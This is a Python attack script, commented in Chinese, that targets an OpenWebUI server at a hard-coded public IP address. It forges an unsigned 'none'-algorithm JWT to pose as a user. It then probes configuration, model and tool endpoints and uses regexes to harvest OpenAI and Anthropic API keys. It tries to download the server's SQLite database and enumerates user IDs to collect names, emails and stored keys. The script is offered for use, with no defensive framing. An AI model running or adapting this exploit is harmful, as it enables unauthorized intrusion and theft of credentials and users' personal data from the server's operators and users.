"""OpenWebUI 深挖 — 用 user role JWT 读用户配置 + 导出 data.db"""
import requests,re,json,urllib3,jwt,time,base64
urllib3.disable_warnings()
BASE="http://107.172.252.204:3000"
s=requests.Session();s.verify=False

# 生成 user role JWT
claims={"id":"admin","name":"admin","role":"user","iat":int(time.time())}
tok=jwt.encode(claims,"",algorithm="none")
print(f"JWT(user): {tok[:50]}...")
auth={"Authorization":f"Bearer {tok}","Accept":"application/json","Content-Type":"application/json"}

# 1. 读取完整用户配置
print("\n=== 用户配置 ===")
for ep in["/api/v1/configs/","/api/v1/configs/user",
          "/api/v1/user/config","/api/v1/user/settings",
          "/api/v1/configs/export","/api/v1/config/export"]:
    r=s.get(f"{BASE}{ep}",headers=auth,timeout=8)
    ct=r.headers.get("Content-Type","")
    if r.status_code==200 and len(r.text)>20 and "json" in ct:
        print(f"  ✅ {ep}: JSON {len(r.text)}b")
        txt=r.text
        keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',txt)
        if keys:print(f"     🔑 {keys[:5]}")
        else:print(f"     📄 {txt[:300]}")

# 2. 尝试 POST 导出
print("\n=== 导出 data.db ===")
for ep in["/api/v1/utils/db/download","/api/v1/utils/db/export"]:
    r=s.post(f"{BASE}{ep}",headers=auth,timeout=10)
    if b"SQLite" in r.content[:20]:
        with open("/tmp/owui_data.db","wb") as f:f.write(r.content)
        print(f"  ✅ {ep}: SQLite {len(r.content)}b saved to /tmp/owui_data.db")
        break

# 3. 读取模型配置（上游 Key 可能在这里）
print("\n=== 模型配置 ===")
for ep in["/api/v1/models/","/api/v1/models/config","/api/v1/models/export"]:
    r=s.get(f"{BASE}{ep}",headers=auth,timeout=8)
    if r.status_code==200 and len(r.text)>20:
        txt=r.text
        if len(txt)<5000:print(f"  {ep}: {txt[:500]}")
        keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',txt)
        ant=re.findall(r'sk-ant-[A-Za-z0-9\-_]{30,}',txt)
        if keys or ant:print(f"  🔑 OpenAI:{keys[:3]} Claude:{ant[:3]}")

# 4. 读工具配置（Function Calling 的 Key）
print("\n=== 工具配置 ===")
r=s.get(f"{BASE}/api/v1/tools/export",headers=auth,timeout=8)
if r.status_code==200 and len(r.text)>20:
    keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',r.text)
    if keys:print(f"  🔑 {keys[:5]}")
    else:print(f"  No sk- in {len(r.text)}b response")

# 5. 枚举所有用户 ID 读配置
print("\n=== 枚举用户 ===")
for uid in range(1,10):
    r=s.get(f"{BASE}/api/v1/users/{uid}",headers=auth,timeout=5)
    if r.status_code==200:
        try:
            u=r.json()
            print(f"  uid={uid}: {u.get('name','?')} email={u.get('email','?')}")
            # 读用户配置
            r2=s.get(f"{BASE}/api/v1/users/{uid}/config",headers=auth,timeout=5)
            if r2.status_code==200:
                keys=re.findall(r'sk-[A-Za-z0-9\-_+/=]{30,}',r2.text)
                if keys:print(f"     🔑 {keys[:3]}")
        except:pass
    elif r.status_code==404:break

print("\nDone.")
